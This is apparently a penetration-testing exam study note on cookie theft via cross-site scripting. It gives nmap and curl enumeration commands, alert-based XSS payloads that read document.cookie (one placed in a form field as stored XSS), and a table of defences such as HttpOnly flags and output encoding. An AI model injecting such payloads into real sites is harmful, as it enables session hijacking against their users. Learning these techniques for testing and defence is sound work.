```markdown
---
tags:
  - cpts
  - penetration-testing
  - cookie-stealing
date: "2023-11-09"
status: complete
difficulty: intermediate
---

# Cookie Stealing - `<script>alert(document.cookie)</script>`

> **🎯 Objective:** Understand and exploit client-side vulnerabilities to steal cookies.

---

## 📋 Overview

Cookie stealing is a technique used by attackers to capture session cookies from web applications. This can be achieved through various methods, including injecting JavaScript into the browser or exploiting cross-site scripting (XSS) vulnerabilities.

**Key Concepts:**
- XSS Vulnerabilities
- Client-Side Attacks
- Session Hijacking

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV --script=http-vhosts,http-userdir-enum,http-apache-negotiation,http-default-accounts,http-git,http-iis-webdav-vuln <TARGET_IP>
```

### Service-Specific Enumeration
```bash
curl -s http://<TARGET_IP>/ | grep -i "cookie"
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| XSS Vulnerabilities | Allows attackers to inject malicious scripts into web pages viewed by other users. | High |
| Insecure Cookies | Lack of secure and HttpOnly flags on cookies can lead to cookie theft. | Medium |

### Misconfiguration Checklist
- [ ] Missing or weak Content Security Policy (CSP)
- [ ] Unprotected endpoints that accept user input without validation
- [ ] Insufficient HTTP-only flag on session cookies

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: XSS Injection
```bash
<script>alert(document.cookie)</script>
```

### Attack Vector 2: Stored XSS
```html
<form action="/submit" method="POST">
    <input type="text" name="name" value="<script>alert(document.cookie)</script>">
</form>
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
N/A

### Persistence & Lateral Movement
N/A

---

## 🗺️ Exam Mental Model

```text
Cookie Stealing -> XSS Vulnerability -> JavaScript Injection -> Document.Cookie Access
```

> [!SUCCESS] Cookie Stealing Rule of Thumb
> Always check for XSS vulnerabilities and ensure cookies are marked as HttpOnly.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| XSS Injection | Use web application firewalls (WAF) to block suspicious requests. | Implement strict input validation and output encoding. |
| Insecure Cookies | Monitor for unusual cookie access patterns. | Set cookies with the HttpOnly flag and enforce secure connections. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. XSS vulnerabilities can be exploited to steal session cookies.
> 2. Ensure cookies are marked as HttpOnly and Secure.
> 3. Implement strict input validation and output encoding.

---

## 🔗 Related Topics

- [[XSS Vulnerabilities]]
- [[Session Hijacking]]
- [[Web Application Security]]

---

## 🧪 Practice

- [ ] HTB Room: CookieMonster
- [ ] CTF Challenge: XSS Injection
- [ ] Reproduce exploit manually without tools
```